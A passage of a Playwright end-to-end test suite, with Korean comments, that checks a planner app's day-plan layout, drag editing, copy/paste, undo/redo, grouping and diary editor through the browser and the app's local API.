      await p.goto("about:blank"); await sleep(1500); // 앱을 닫아 둬요 — 그 사이 서버 알람이 가도 받을 창이 없어요 (따라잡기만 검사)
      const late = (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + now.day, text: "늦게 연 자동 집중", start: now.hm, mins: 60 } })).json()).plan;
      await ctx.request.patch(BASE + "/api/plans/" + late.id, { headers: H, data: { auto_focus: 30 } });
      await go("#/", 4500);
      const cu = await p.evaluate(() => ({ title: document.title, ban: [...document.querySelectorAll("#af-stack .af-ban")].map((x) => x.textContent).join(" | ").slice(0, 90) }));
      const mm = +(cu.title.match(/(\d+):\d\d · 집중 중/) || [])[1];
      await p.click("#timer-btn").catch(() => {}); await sleep(300); await p.click("#tm-stop").catch(() => {}); await sleep(300);
      await go("#/", 4000); // 멈춘 건 다시 켜지 않아요
      const again = await p.evaluate(() => /집중 중/.test(document.title));
      ok(/늦게 연 자동 집중/.test(cu.ban) && mm >= 23 && mm <= 25 && !again && !errs.length, `${tv} · 자동 집중 — 늦게 열어도 남은 ${mm}분으로 켜짐 · 멈추면 다시 안 켜짐 ${!again} ${JSON.stringify(cu)}${errs.length ? " — " + errs[0] : ""}`);
      await ctx.request.delete(BASE + "/api/plans/" + late.id, { headers: H });
    });
    await sec("plan-short", async () => {
    {
      errs = [];
      const ahead = tv === "컴퓨터" ? 3 : 4; // 다른 검사 계획 · 다른 크기 검사와 날짜가 안 겹치게
      const day = await p.evaluate((n) => { const d = new Date(Date.now() + n * 864e5); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; }, ahead);
      const add = async (text, start, mins) => (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text, start, mins } })).json()).plan;
      const rest = await add("짧은 휴식", "08:55", 5); await add("짧은 뒤 시험", "09:00", 50); await add("겹침 A", "13:00", 60); await add("겹침 B", "13:30", 30);
      await go("#/calendar/" + day, 2500);
      await p.evaluate(() => [...document.querySelectorAll("#dp-grid .block")].find((x) => x.querySelector("[data-edit]")?.textContent === "짧은 휴식")?.scrollIntoView({ block: "center" }));
      await sleep(300);
      // 2026-11-02 (줌): 모든 계획이 같은 블록(체크 있음) · 5분 = 한 줄(21px) · 1시간 = 252px · 진짜 겹침만 나란히
      // 2026-11-18: 폰(720px 이하)은 1시간 = 168px · 최소 높이 = 5분(14px) (day.js HOUR_PX_PHONE · ONE_H_PHONE)
      const HOUR_H = w <= 720 ? 168 : 252, MIN_H = w <= 720 ? 14 : 20;
      const L = await p.evaluate(() => {
        const r = (t) => { const b = [...document.querySelectorAll("#dp-grid [data-id]")].find((x) => x.querySelector("[data-edit]")?.textContent === t); if (!b) return null; const q = b.getBoundingClientRect(); return { top: q.top, h: q.height, left: q.left, w: q.width, cls: b.className, chk: !!b.querySelector("input.check") }; };
        const hr = (h) => document.querySelector(`#dp-grid .hour[data-h="${h}"]`)?.getBoundingClientRect().height || 0;
        return { rest: r("짧은 휴식"), test: r("짧은 뒤 시험"), a: r("겹침 A"), b: r("겹침 B"), h8: hr(8), h11: hr(11) };
      });
      const stacked = L.rest && L.test && (L.test.top >= L.rest.top + L.rest.h - 1 || L.test.left >= L.rest.left + L.rest.w - 1 || L.rest.left >= L.test.left + L.test.w - 1); // 위아래 또는 나란히 — 겹치지 않으면 돼요
      const full = L.test && L.a && L.test.w >= L.a.w * 1.8; // 50분 시험은 겹치는 게 없으니 넓게 (겹침 A/B 는 반씩)
      ok(stacked && L.rest.chk && Math.abs(L.rest.h - MIN_H) <= 2 && Math.round(L.h8) === HOUR_H && Math.round(L.h11) === HOUR_H && L.b?.left > L.a?.left + 50 && full && L.rest.left === L.test.left && !errs.length,
        `${tv} · 하루 계획표 — 5분 휴식 체크 ${L.rest?.chk} · 바로 뒤 시험과 안 겹침 ${stacked} · 휴식 높이 ${Math.round(L.rest?.h)}px · 8시 칸 ${Math.round(L.h8)}px · 50분 넓게 ${full} · 진짜 겹침 나란히 ${L.b?.left > L.a?.left + 50}${errs.length ? " — " + errs[0] : ""}`);
      if (tv === "컴퓨터") {
        // 빈 칸 시각: 휴식 바로 위(08:50~08:55) → "+ 08:50에 추가"
        const sx = await p.evaluate(() => document.querySelector('#dp-grid .hour[data-h="8"] [data-slot]').getBoundingClientRect().left + 40);
        await p.mouse.move(sx, L.rest.top - 4); await sleep(150);
        const slot = await p.evaluate(() => document.querySelector('#dp-grid .hour[data-h="8"] [data-slot]').textContent);
        // 짧은 블록도 끌어서 옮겨요: 10분(42px) 아래로 → 09:05
        const x = L.rest.left + 120, y = L.rest.top + L.rest.h / 2;
        await p.mouse.move(x, y); await p.mouse.down();
        for (let k = 1; k <= 4; k++) { await p.mouse.move(x, y + (42 * k) / 4); await sleep(30); }
        await p.mouse.up(); await sleep(1500);
        const moved = (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans.find((q) => q.id === rest.id)?.start;
        ok(slot === "+ 08:50에 추가" && moved === "09:05", `${tv} · 짧은 계획 — 빈 칸 "${slot}" · 끌어서 내리면 ${moved}`);
      }
    }

    });
    // 할 일 칸 여러 줄: Shift+Enter 줄바꿈 · Tab 들여쓰기 · ⇧Tab 내어쓰기 · Enter 저장, 블록 제목에 들여쓴 그대로 (2026-11-10)
    await sec("plan-indent", async () => {
      errs = [];
      const day = await p.evaluate((n) => { const d = new Date(Date.now() + n * 864e5); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; }, tv === "컴퓨터" ? 5 : 6);
      const pl = (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text: "들여쓰기 검사", start: "15:00", mins: 90 } })).json()).plan;
      await go("#/calendar/" + day, 2500);
      const blk = p.locator(`#dp-grid .block[data-id="${pl.id}"]`);
      await blk.scrollIntoViewIfNeeded(); await blk.click({ button: "right", position: { x: 60, y: 30 } }); await p.click('.cm [data-k="edit"]'); await sleep(500);
      const ta = p.locator("[data-slot-form] [name=text] >> visible=true");
      await ta.click(); await p.keyboard.press("ControlOrMeta+A"); await p.keyboard.type("준비물"); await p.keyboard.press("Shift+Enter"); await p.keyboard.type("노트북");
      await p.keyboard.press("Tab"); await p.keyboard.press("Tab"); await p.keyboard.press("Shift+Tab");
      const typed = await ta.inputValue(), tall = await ta.evaluate((x) => x.getBoundingClientRect().height);
      await p.keyboard.press("Enter"); await sleep(1500);
      const saved = (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans.find((q) => q.id === pl.id)?.text;
      const shown = await p.evaluate((id) => document.querySelector(`#dp-grid .block[data-id="${id}"] [data-edit]`)?.textContent ?? null, pl.id);
      ok(typed === "준비물\n  노트북" && tall > 40 && saved === typed && shown === typed && !errs.length, `${tv} · 할 일 들여쓰기 — Tab 두 번 · ⇧Tab 한 번 → ${JSON.stringify(typed)} · 칸 높이 ${Math.round(tall)}px · 저장 ${JSON.stringify(saved)} · 블록 ${JSON.stringify(shown)}${errs.length ? " — " + errs[0] : ""}`);
    });
    // ---------- ⑯ 홈 Day 쪽 ‹ 날짜 › — 내일 · 다른 날 보기와 끌어 넣기 · 고른 날 기억 (2026-10-15) ----------
    await sec("home-day", async () => {
    try {
      errs = [];
      await p.evaluate(() => { localStorage.setItem("trio-home-page", "3"); localStorage.setItem("trio-guide-off", "1"); localStorage.removeItem("trio-home-day"); });
      await go("#/", 2500);
      const dn = () => p.evaluate(() => { const svg = document.querySelector(".pg-slide:not(.out) svg.ch-day-clock"); return { label: svg?.querySelector(".ch-dnav-t")?.textContent || "", cap: svg?.querySelector(".ch-cap")?.textContent || "", hand: !!svg?.querySelector(".ch-hand"), todayBtn: !!svg?.querySelector('[data-dnav="today"]'), kept: localStorage.getItem("trio-home-day"), hash: location.hash }; });
      // 이번 달 밖의 날(예: 1일의 어제)은 따로 불러와요 → "불러오는 중"이 사라질 때까지 (0.5초 고정이면 달 첫날에 실패했어요, 2026-12-01)
      const tap = async (k) => { await p.click(`.pg-slide:not(.out) svg [data-dnav="${k}"]`); await sleep(200); await until(() => p.evaluate(() => !/불러오는 중/.test(document.querySelector(".pg-slide:not(.out) svg.ch-day-clock")?.textContent || "")), 4000); };
      const at = (m) => p.evaluate((m) => { const svg = document.querySelector(".pg-slide:not(.out) svg[data-dial]"); const [cx, cy, ri, ro] = svg.dataset.dial.split(" ").map(Number), r = (ri + ro) / 2, a = (m / 1440) * 2 * Math.PI - Math.PI / 2; const q = new DOMPoint(cx + r * Math.cos(a), cy + r * Math.sin(a)).matrixTransform(svg.getScreenCTM()); return [q.x, q.y]; }, m);
      const d0 = await dn();
      await tap("next"); const d1 = await dn();
      ok(d0.cap === "오늘 점수" && d0.hand && !d0.todayBtn && d1.cap === "내일 계획" && !d1.hand && d1.todayBtn && /^\d{4}-\d{2}-\d{2}$/.test(d1.kept || ""),
        `${tv} · Day 쪽 › → 내일 — "${d0.label}" ${d0.cap} → "${d1.label}" ${d1.cap} · 바늘 ${d1.hand} · 오늘로 ${d1.todayBtn}`);
      if (tv === "컴퓨터") {
        // 내일에 끌어 넣기 (10:00 → 11:00) → 고른 날짜로 저장
        await p.mouse.move(...await at(600)); await p.mouse.down();
        for (let m = 605; m <= 660; m += 5) await p.mouse.move(...await at(m));
        await p.mouse.up(); await sleep(250);
        await p.keyboard.type("내일 끌기"); await p.keyboard.press("Enter"); await sleep(1500);
        const tp = (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + d1.kept, { headers: H })).json()).plans.find((x) => x.text === "내일 끌기");
        // 새로 열어도 고른 날 · 지난 날짜를 기억해 두었으면 오늘부터 · ‹ 어제 · 오늘로
        await go("#/", 2500); const d2 = await dn();
        await p.evaluate(() => localStorage.setItem("trio-home-day", "2020-01-01")); await go("#/", 2500); const d3 = await dn();
        await tap("prev"); const d4 = await dn(); await tap("today"); const d5 = await dn();
        // 내일에서 링을 끌지 않고 누르면 내일 하루 계획표
        await tap("next"); await p.mouse.click(...await at(300)); await sleep(900);
        const h6 = await p.evaluate(() => location.hash);
        ok(tp?.start === "10:00" && tp?.mins === 60 && d2.cap === "내일 계획" && d3.cap === "오늘 점수" && d4.cap === "어제 점수" && d5.cap === "오늘 점수" && h6 === "#/calendar/" + d1.kept && !errs.length,
          `${tv} · 내일에 끌어 넣기 ${tp ? tp.start + " " + tp.mins + "분" : "없음"} · 새로 열어도 ${d2.cap} · 지난 기억 → ${d3.cap} · ‹ ${d4.cap} · 오늘로 ${d5.cap} · 링 → ${h6}${errs.length ? " — " + errs[0] : ""}`);
      }
      await p.evaluate(() => { localStorage.removeItem("trio-home-day"); localStorage.removeItem("trio-home-page"); });
    } catch (e) { ok(false, `${tv} · Day 쪽 ‹ 날짜 › — ${String(e.message).split("\n")[0]} (지금 시각에 따라 .hud-pad 가 › 를 가리는 기존 문제일 수 있어요)`); }

    });
    // ---------- ⑰ 계획 복사 · 붙여넣기 (⌘C · ⌘V · ⌘Z, Ctrl 도 돼요) — 하루 계획표 · 홈 시계 (2026-10-16) ----------
    await sec("plan-copy", async () => {
    if (tv === "컴퓨터") {
      errs = [];
      const day = await p.evaluate(() => { const d = new Date(Date.now() + 7 * 864e5); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
      const add = async (text, start, mins, priority) => (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text, start, mins, ...(priority ? { priority } : {}) } })).json()).plan;
      const list = async (d) => (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + d, { headers: H })).json()).plans.map((x) => `${x.start} ${x.mins} ${x.text}${x.priority ? " " + x.priority : ""}`).sort();
      await add("복사 A", "09:00", 60, "high"); await add("복사 B", "10:00", 30);
      await go("#/calendar/" + day, 2500);
      const blockAt = (t) => p.evaluate((t) => { const b = [...document.querySelectorAll("#dp-grid .block")].find((x) => x.querySelector("[data-edit]")?.textContent === t); b?.scrollIntoView({ block: "center" }); const r = b?.getBoundingClientRect(); return r ? [r.left + Math.min(200, r.width / 2), r.top + r.height / 2] : [0, 0]; }, t);
      const hourAt = (h) => p.evaluate((h) => { const r = document.querySelector(`#dp-grid .hour[data-h="${h}"]`); r.scrollIntoView({ block: "center" }); const q = r.getBoundingClientRect(); return [q.left + 300, q.top + 2]; }, h);
      const shiftClick = async ([x, y]) => { await p.keyboard.down("Shift"); await p.mouse.click(x, y); await p.keyboard.up("Shift"); };
      // 하나: A 에 마우스 → ⌘C → 14시 칸에 마우스 → ⌘V → 14:00 (우선순위까지) → ⌘Z 로 되돌리기
      await p.mouse.move(...await blockAt("복사 A")); await p.keyboard.press("Control+C"); await sleep(200);
      await p.mouse.move(...await hourAt(14)); await p.keyboard.press("Control+V"); await sleep(1500);
      const one = await list(day);
      await p.keyboard.press("Control+Z"); await sleep(1500);
      const undone = await list(day);
      await p.keyboard.press("Control+Shift+Z"); await sleep(1500); // 공용 되돌리기 기록(undo.js): 다시 하기 → 또 되돌리기
      const redone = await list(day);
      await p.keyboard.press("Meta+Z"); await sleep(1500);
      const undone2 = await list(day);
      // 여러 개: Shift+클릭 A · B → ⌘C → 16시 칸 → ⌘V → 16:00 · 17:00 (간격 그대로)
      await shiftClick(await blockAt("복사 A")); await shiftClick(await blockAt("복사 B"));
      const sel = await p.evaluate(() => document.querySelectorAll("#dp-grid .block.sel").length);
      await p.keyboard.press("Control+C"); await sleep(200);
      await p.mouse.move(...await hourAt(16)); await p.keyboard.press("Control+V"); await sleep(2000);
      const multi = await list(day);
      ok(one.includes("14:00 60 복사 A high") && undone.length === 2 && redone.includes("14:00 60 복사 A high") && redone.length === 3 && undone2.length === 2 && sel === 2 && multi.includes("16:00 60 복사 A high") && multi.includes("17:00 30 복사 B") && multi.length === 4 && !errs.length,
        `${tv} · 계획 복사 · 붙여넣기 — 14시에 ${one.includes("14:00 60 복사 A high")} · ⌘Z ${undone.length === 2} · ⌘⇧Z ${redone.length === 3} · 또 ⌘Z ${undone2.length === 2} · Shift+클릭 ${sel}개 → 16:00 · 17:00 ${multi.includes("17:00 30 복사 B")}${errs.length ? " — " + errs[0] : ""}`);
      // 다른 앱에서 복사한 "07:00–07:30 이름" 줄은 계획으로 · 그냥 글은 그대로 무시 (마우스가 시간표 밖이면 줄에 적힌 시각에)
      await p.mouse.move(5, 5);
      const pasteText = (t) => p.evaluate((t) => { const dt = new DataTransfer(); dt.setData("text/plain", t); document.dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true })); }, t);
      await pasteText("07:00–07:30 아침 운동"); await sleep(1500);
      await pasteText("그냥 글이에요"); await sleep(800);
      const txt = await list(day);
      ok(txt.includes("07:00 30 아침 운동") && txt.length === 5, `${tv} · 다른 앱의 계획 줄 붙여넣기 ${txt.includes("07:00 30 아침 운동")} · 그냥 글은 무시 ${txt.length === 5}`);
      // 홈 시계: 조각에 마우스 → ⌘C → 링 20시 자리에 마우스 → ⌘V → 오늘 20:00
      const today = await p.evaluate(() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
      await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + today, text: "홈 복사", start: "06:00", mins: 30 } });
      await p.evaluate(() => { localStorage.setItem("trio-home-page", "3"); localStorage.removeItem("trio-home-day"); });
      await go("#/", 2500);
      const seg = await p.evaluate(() => { const b = [...document.querySelectorAll(".pg-slide:not(.out) svg .ch-block")].find((x) => /홈 복사/.test(x.querySelector("title")?.textContent || "")); const r = b?.getBoundingClientRect(); return r ? [r.left + r.width / 2, r.top + r.height / 2] : [0, 0]; });
      await p.mouse.move(...seg); await sleep(150); await p.keyboard.press("Control+C"); await sleep(200);
      const ring = await p.evaluate(() => { const svg = document.querySelector(".pg-slide:not(.out) svg[data-dial]"); const [cx, cy, ri, ro] = svg.dataset.dial.split(" ").map(Number), r = (ri + ro) / 2, a = (1200 / 1440) * 2 * Math.PI - Math.PI / 2; const q = new DOMPoint(cx + r * Math.cos(a), cy + r * Math.sin(a)).matrixTransform(svg.getScreenCTM()); return [q.x, q.y]; });
      await p.mouse.move(...ring); await sleep(150); await p.keyboard.press("Control+V"); await sleep(1800);
      const home = await list(today);
      ok(home.includes("20:00 30 홈 복사"), `${tv} · 홈 시계 — 조각 복사 → 링 20시에 붙여넣기 ${home.includes("20:00 30 홈 복사")}`);
      await p.evaluate(() => localStorage.removeItem("trio-home-page"));
    }

    });
    // ---------- ㉑ 계획 되돌리기 (⌘Z · ⌘⇧Z · Ctrl+Y, 2026-10-22) — 옮기기 · 길이 · 이름 · 지우기(다시 만들어요) · 추가(빈 다음 칸에서도) · 서버에도 반대 요청 ----------
    await sec("plan-undo", async () => {
    if (tv === "컴퓨터") {
      errs = [];
      try {
        const day = new Date(Date.now() + 9 * 3600e3 + 9 * 864e5).toISOString().slice(0, 10);
        const list = async () => (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans.map((x) => `${x.start} ${x.mins} ${x.text}`).sort().join(" / ");
        for (const [text, start, mins] of [["되돌 A", "09:00", 60], ["되돌 B", "13:00", 30]]) await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text, start, mins } });
        await go("#/calendar/" + day, 2500);
        const box = (t) => p.evaluate((t) => { const b = [...document.querySelectorAll("#dp-grid .block")].find((x) => x.querySelector("[data-edit]")?.textContent === t); b?.scrollIntoView({ block: "center" }); const r = b?.getBoundingClientRect(); return r && { x: r.left, y: r.top, w: r.width, h: r.height }; }, t);
        const hourY = (h) => p.evaluate((h) => document.querySelector(`#dp-grid .hour[data-h="${h}"]`).getBoundingClientRect().top, h);
        const key = async (k) => { await p.keyboard.press(k); await sleep(1600); return list(); };
        const start = await list();
        // 옮기기: A 를 끌어서 아래로 → ⌘Z 제자리 → ⌘⇧Z 다시
        let b = await box("되돌 A"); const dy = (await hourY(11)) - (await hourY(9)), x = b.x + Math.min(200, b.w / 2);
        await p.mouse.move(x, b.y + b.h / 2); await p.mouse.down(); await p.mouse.move(x, b.y + b.h / 2 + dy / 2, { steps: 5 }); await p.mouse.move(x, b.y + b.h / 2 + dy, { steps: 5 }); await p.mouse.up(); await sleep(1600);
        const moved = await list(); await p.mouse.move(5, 300);
        const mUndo = await key("Meta+z"), mRedo = await key("Meta+Shift+z"), mUndo2 = await key("Control+z");
        // 길이: B 아래 모서리를 끌어서 늘리기 → Ctrl+Z
        b = await box("되돌 B"); const dh = ((await hourY(14)) - (await hourY(13))) / 2;
        await p.mouse.move(b.x + 100, b.y + b.h - 3); await p.mouse.down(); await p.mouse.move(b.x + 100, b.y + b.h - 3 + dh / 2, { steps: 4 }); await p.mouse.move(b.x + 100, b.y + b.h - 3 + dh, { steps: 4 }); await p.mouse.up(); await sleep(1600);
        const resized = await list(), rUndo = await key("Control+z");
        // 이름: 두 번 눌러 고치기 → ⌘Z
        await p.locator("#dp-grid [data-edit]", { hasText: "되돌 A" }).dblclick(); await sleep(200);
        await p.keyboard.type("되돌 A2"); await p.keyboard.press("Enter"); await sleep(1600);
        const renamed = await list(), nUndo = await key("Meta+z");
        // 지우기(우클릭) → ⌘Z 다시 만들어요 → Ctrl+Y 다시 지움 → ⌘Z
        b = await box("되돌 B"); await p.mouse.click(b.x + 60, b.y + b.h / 2, { button: "right" }); await sleep(200); await p.click('.cm [data-k="del"]'); await sleep(1600);
        const deleted = await list(), dUndo = await key("Meta+z"), dRedo = await key("Control+y"), dUndo2 = await key("Meta+z");
        // 추가: 빈 칸 누르고 Enter → (다음 칸이 열려 있어도) ⌘Z 로 지워져요 → ⌘⇧Z
        const hr = await p.evaluate(() => { const r = document.querySelector('#dp-grid .hour[data-h="15"] [data-slot]'); r.scrollIntoView({ block: "center" }); const q = r.getBoundingClientRect(); return [q.left + 40, q.top + 3]; });
        await p.mouse.click(hr[0], hr[1]); await sleep(300);
        await p.locator("[data-slot-form] [name=text]").fill("되돌 새것"); await p.keyboard.press("Enter"); await sleep(1600);
        await p.keyboard.press("Escape"); await sleep(200); // 글 칸에 커서가 있으면(비어 있어도) ⌘Z 는 글 되돌리기 — 창을 닫고 나서
        const added = await list(), aUndo = await key("Meta+z"), aRedo = await key("Meta+Shift+z");
        const A0 = "09:00 60 되돌 A / 13:00 30 되돌 B";
        ok(start === A0 && moved !== A0 && mUndo === A0 && mRedo === moved && mUndo2 === A0 && resized !== A0 && rUndo === A0 && renamed.includes("되돌 A2") && nUndo === A0
          && deleted === "09:00 60 되돌 A" && dUndo === A0 && dRedo === "09:00 60 되돌 A" && dUndo2 === A0 && added.includes("15:00 60 되돌 새것") && aUndo === A0 && aRedo === added && !errs.length,
          `${tv} · 계획 되돌리기 — 옮기기 ${moved.split(" / ")[0]} → ⌘Z ${mUndo === A0} → ⌘⇧Z ${mRedo === moved} · 길이 Ctrl+Z ${rUndo === A0} · 이름 ⌘Z ${nUndo === A0} · 지우기 ⌘Z ${dUndo === A0} · Ctrl+Y ${dRedo === "09:00 60 되돌 A"} · 추가 ⌘Z ${aUndo === A0} · ⌘⇧Z ${aRedo === added}${errs.length ? " — " + errs[0] : ""}`);
      } catch (e) { ok(false, `${tv} · 계획 되돌리기 — ${String(e.message).split("\n")[0]}`); }
    }

    });
    // ---------- 하루 계획표 — 창 값 지키기 · 짧은 계획 한 줄 · 상자로 고르기 → 그룹 · 지우기 · 되돌리기 (2026-11-02) ----------
    await sec("plan-multi", async () => {
    try {
      errs = [];
      const ahead = tv === "컴퓨터" ? 11 : 12;
      const day = await p.evaluate((n) => { const d = new Date(Date.now() + n * 864e5); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; }, ahead);
      const plans = async () => (await (await ctx.request.get(BASE + "/api/plans?periods=D:" + day, { headers: H })).json()).plans;
      for (const x of await plans()) await ctx.request.delete(BASE + "/api/plans/" + x.id, { headers: H });
      const add = async (text, start, mins) => (await (await ctx.request.post(BASE + "/api/plans", { headers: H, data: { scope: "day", period: "D:" + day, text, start, mins } })).json()).plan;
      await add("묶음 A", "10:00", 30); await add("묶음 B", "10:30", 30);
      await add("일분", "11:00", 1); await add("오분", "11:30", 5); await add("붙음 1", "12:00", 1); await add("붙음 2", "12:03", 1); await add("긴 일", "11:00", 90);
      await go("#/calendar/" + day, 2500);
      // 1분 · 5분 · 10분: 모두 체크 있는 블록 · 화면에서 서로 안 겹침 · 체크를 누르면 끝냄
      await add("십분", "11:40", 10);
      await go("#/calendar/" + day, 2500);
      await p.evaluate(() => document.querySelector('#dp-grid .hour[data-h="11"]').scrollIntoView({ block: "center" })); await sleep(200);
      const R = await p.evaluate(() => [...document.querySelectorAll("#dp-grid .blocks > [data-id], #dp-grid .blocks > .grp")].map((b) => { const r = b.getBoundingClientRect(); return { t: b.querySelector("[data-edit]")?.textContent, chk: !!b.querySelector(":scope > input.check"), x: r.left, y: r.top, w: r.width, h: r.height }; }));
      const hit = (a, b) => a.x < b.x + b.w - 1 && b.x < a.x + a.w - 1 && a.y < b.y + b.h - 1 && b.y < a.y + a.h - 1;
      const clash = R.flatMap((a, i) => R.slice(i + 1).filter((b) => hit(a, b)).map((b) => a.t + "×" + b.t));
      const shortsOk = ["일분", "오분", "십분", "붙음 1", "붙음 2"].every((t) => R.find((r) => r.t === t)?.chk);
      const toggled = [];
      for (const t of ["일분", "오분", "십분"]) {
        const id = (await plans()).find((x) => x.text === t)?.id;
        await p.click(`#dp-grid [data-toggle="${id}"]`); await sleep(1200);
        toggled.push(!!(await plans()).find((x) => x.id === id)?.done);
      }
      ok(shortsOk && toggled.every(Boolean) && !clash.length && !errs.length,
        `${tv} · 1분 · 5분 · 10분 체크 ${shortsOk} · 눌러서 끝냄 ${toggled.join("/")} · 화면 겹침 ${clash.join(" ") || "없음"}${errs.length ? " — " + errs[0] : ""}`);
      if (tv === "컴퓨터") {
        // 추가 창: 시각을 바꾸면 안내도 따라가요 · 1분 틱 · 다른 곳 변경(trio:changed)에도 창과 적던 값이 그대로
        const q = await ctx.newPage(); q.on("pageerror", (e) => errs.push(e.message));
        await q.clock.install();
        const td = await q.evaluate(() => { const d = new Date(); return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, "0")}-${String(d.getDate()).padStart(2, "0")}`; });
        await q.goto(BASE + "/#/calendar/" + td); await q.waitForSelector("#dp-grid .hour", { timeout: 15000 }); await q.waitForTimeout(1500);
        await q.evaluate(() => document.querySelector('#dp-grid .hour[data-h="20"] [data-slot]').click()); await q.waitForTimeout(300);
        await q.fill("[data-slot-form] [name=at]", "20:37");
        const ph = await q.getAttribute("[data-slot-form] [name=text]", "placeholder");
        await q.fill("[data-slot-form] [name=text]", "쓰던 글"); await q.selectOption("[data-slot-form] [name=mins]", "45");
        await q.clock.fastForward("01:05"); await q.waitForTimeout(300);
        await q.evaluate(() => window.dispatchEvent(new CustomEvent("trio:changed", { detail: { kind: "plans" } }))); await q.waitForTimeout(1500);
        const kept = await q.evaluate(() => { const f = document.querySelector("[data-slot-form]"); return f && `${f.at.value}|${f.text.value}|${f.mins.value}`; });
        await q.close();
        ok(ph === "20:37에 할 일" && kept === "20:37|쓰던 글|45" && !errs.length, `${tv} · 추가 창 — 시각 따라 안내 "${ph}" · 틱 + trio:changed 뒤에도 "${kept}"${errs.length ? " — " + errs[0] : ""}`);
        // 상자로 고르기: 빈 곳(시각 줄)에서 끌어 묶음 A · B → 그룹으로 묶기 → ⌘Z 풀림 → ⌘⇧Z 다시 → 상자 → 삭제 → ⌘Z 둘 다 그룹째 다시
        const lassoAB = async () => {
          const g = await p.evaluate(() => { const h = document.querySelector('#dp-grid .hour[data-h="10"]'); h.scrollIntoView({ block: "center" }); const r = h.getBoundingClientRect(); return { x: r.left + 20, y: r.top, h: r.height }; });
          await p.mouse.move(g.x, g.y - 6); await p.mouse.down(); await p.mouse.move(g.x + 150, g.y + g.h / 2, { steps: 4 }); await p.mouse.move(g.x + 220, g.y + g.h * 0.9, { steps: 4 }); await p.mouse.up(); await sleep(250);
          return p.evaluate(() => document.querySelector("#dp-selbar:not([hidden]) .sb-n")?.textContent || "");
        };
        const gid = async () => { const l = await plans(); const a = l.find((x) => x.text === "묶음 A"), b = l.find((x) => x.text === "묶음 B"); return !a || !b ? "없음" : a.group_id && a.group_id === b.group_id ? "묶임" : "따로"; };
        const n1 = await lassoAB();
        await p.click('#dp-selbar [data-sb="group"]'); await sleep(1600);
        const g1 = await gid(), grpDom = await p.evaluate(() => document.querySelectorAll("#dp-grid .grp .grp-row").length);
        await p.mouse.move(5, 300);
        await p.keyboard.press("Meta+z"); await sleep(1600); const g2 = await gid();
        await p.keyboard.press("Meta+Shift+z"); await sleep(1600); const g3 = await gid();
        await go("#/calendar/" + day, 2500);
        const n2 = await lassoAB();
        await p.click('#dp-selbar [data-sb="del"]'); await sleep(1600); const g4 = await gid();
        await p.mouse.move(5, 300); await p.keyboard.press("Meta+z"); await sleep(2500); const g5 = await gid();
        ok(n1 === "2개 선택" && g1 === "묶임" && grpDom === 2 && g2 === "따로" && g3 === "묶임" && n2 === "2개 선택" && g4 === "없음" && g5 === "묶임" && !errs.length,
          `${tv} · 여러 개 고르기 — 상자 "${n1}" → 묶기 ${g1} (줄 ${grpDom}) → ⌘Z ${g2} → ⌘⇧Z ${g3} → 상자 "${n2}" 삭제 ${g4} → ⌘Z ${g5}${errs.length ? " — " + errs[0] : ""}`);
        // 되돌리기는 그 사이 바뀐 계획을 덮지 않아요 (expect → 409)
        const a = (await plans()).find((x) => x.text === "일분");
        const r1 = await ctx.request.patch(BASE + "/api/plans/" + a.id, { headers: H, data: { start: "09:00", expect: { start: "07:00" } } });
        ok(r1.status() === 409 && (await plans()).find((x) => x.id === a.id)?.start === "11:00", `${tv} · 되돌리기 덮어쓰기 막기 — 다른 값이면 ${r1.status()}`);
      }
    } catch (e) { ok(false, `${tv} · 하루 계획표 여러 개 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ㉒ 일기 블록 편집기 되돌리기 (2026-10-22) — 글 치기 · Enter 나누기 · "- " 목록 바꾸기를 한 단계씩 ⌘Z, ⌘⇧Z 로 다시, 저장된 값도 같이 ----------
    await sec("diary-undo", async () => {
    try {
      errs = [];
      const day = new Date(Date.now() + 9 * 3600e3 - (w > 600 ? 3 : 4) * 864e5).toISOString().slice(0, 10), MODK = w > 600 ? "Meta" : "Control";
      await ctx.request.put(BASE + "/api/diary", { headers: H, data: { day, body: "", blocks: { v: 1, blocks: [] }, mood: null } });
      const server = async () => { const d = (await (await ctx.request.get(BASE + "/api/diary?day=" + day, { headers: H })).json()).diary; return (d?.blocks ? JSON.parse(d.blocks).blocks : []).map((x) => `${x.type}:${x.text}`).join(" | "); };
      const local = () => p.evaluate(() => [...document.querySelectorAll(".diary-doc .nb")].map((x) => `${x.dataset.type}:${x.querySelector(".nb-text")?.textContent || ""}`).join(" | "));
      await go("#/diary/" + day, 2500);
      await p.click(".diary-doc .nb-text"); await p.keyboard.type("첫 줄 글"); await sleep(800);
      await p.keyboard.press("Enter"); await p.keyboard.type("- 목록"); await sleep(2000);
      const typed = await local(), saved = await server();
      const steps = []; for (let i = 0; i < 4; i++) { await p.keyboard.press(MODK + "+z"); await sleep(250); steps.push(await local()); }
      const caret = await p.evaluate(() => [document.activeElement?.closest(".nb")?.dataset.type, getSelection().anchorOffset]);
      await sleep(1800); const savedUndo = await server();
      for (let i = 0; i < 4; i++) { await p.keyboard.press(MODK + "+Shift+z"); await sleep(250); }
